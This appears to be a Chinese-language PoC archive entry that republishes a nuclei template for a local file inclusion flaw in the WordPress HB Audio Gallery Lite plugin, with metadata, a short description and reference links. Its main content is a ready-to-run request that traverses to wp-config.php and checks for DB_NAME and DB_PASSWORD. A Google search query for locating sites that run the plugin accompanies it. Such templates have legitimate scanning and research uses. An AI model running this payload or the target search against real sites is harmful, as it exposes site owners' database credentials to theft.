---
title: 'hb-audio-lfi: Wordpress HB Audio Gallery Lite - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: Wordpress HB Audio Gallery Lite
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/hb-audio-lfi.yaml
biupoc_url: https://poc.biu.life/ti/2pbvv4jSBDp7dBViB5j0caWcq0XeaQ8hVqgu0RZx7JlQ_qKpamcxS-F8yYaL70ksqii3OLLXu6ql_hAhbls7tqz3DMr_DNnZA9qp2bctWZ9rOgqt-8SwHPCx
references:
- https://www.exploit-db.com/exploits/39589
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-hb-audio-gallery-lite-arbitrary-file-download-1-0-0
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-hb-audio-gallery-lite-arbitrary-file-download-1-0-0/
- https://patchstack.com/database/wordpress/plugin/hb-audio-gallery-lite/vulnerability/wordpress-hb-audio-gallery-lite-plugin-1-0-0-arbitrary-file-download
- https://vigilance.fr/vulnerability/WordPress-HB-Audio-Gallery-Lite-directory-traversal-19212
- https://eworldlinx.com/top-50-most-attacked-wordpress-plugins-this-week/
- https://www.pluginvulnerabilities.com/2016/04/18/not-all-vulnerabilities-in-wordpress-plugins-get-fixed-in-a-timely-manner/
- https://gist.github.com/CCrashBandicot?direction=asc&sort=created
---

# hb-audio-lfi: Wordpress HB Audio Gallery Lite - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2pbvv4jSBDp7dBViB5j0caWcq0XeaQ8hVqgu0RZx7JlQ_qKpamcxS-F8yYaL70ksqii3OLLXu6ql_hAhbls7tqz3DMr_DNnZA9qp2bctWZ9rOgqt-8SwHPCx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wordpress HB Audio Gallery Lite
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wordpress HB Audio Gallery Lite is vulnerable to local file inclusion.

## PoC

```yaml
id: hb-audio-lfi

info:
  name: Wordpress HB Audio Gallery Lite - Local File Inclusion
  author: dhiyaneshDK
  severity: high
  description: Wordpress HB Audio Gallery Lite is vulnerable to local file inclusion.
  reference:
    - https://packetstormsecurity.com/files/136340/WordPress-HB-Audio-Gallery-Lite-1.0.0-Arbitrary-File-Download.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
    google-query: inurl:/wp-content/plugins/hb-audio-gallery-lite
  tags: wp,packetstorm,wordpress,wp-plugin,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/hb-audio-gallery-lite/gallery/audio-download.php?file_path=../../../../wp-config.php&file_size=10'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100d8d02c4ed07eedbcbaebd976a9a2036f654f81dc8cad4c7d057863cff7c9da2702203f0f1bee4d3a81177b4a826bc578c15833d41609f3e88ec2b26c4e6beb408a8c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hb-audio-lfi-wordpress-hb-audio-gallery-lite-local-file-inclusion.yaml`](../../pocs/2025/2025_hb-audio-lfi-wordpress-hb-audio-gallery-lite-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/hb-audio-lfi.yaml
- https://www.exploit-db.com/exploits/39589
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-hb-audio-gallery-lite-arbitrary-file-download-1-0-0
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-hb-audio-gallery-lite-arbitrary-file-download-1-0-0/
- https://patchstack.com/database/wordpress/plugin/hb-audio-gallery-lite/vulnerability/wordpress-hb-audio-gallery-lite-plugin-1-0-0-arbitrary-file-download
- https://vigilance.fr/vulnerability/WordPress-HB-Audio-Gallery-Lite-directory-traversal-19212
- https://eworldlinx.com/top-50-most-attacked-wordpress-plugins-this-week/
- https://www.pluginvulnerabilities.com/2016/04/18/not-all-vulnerabilities-in-wordpress-plugins-get-fixed-in-a-timely-manner/
- https://gist.github.com/CCrashBandicot?direction=asc&sort=created
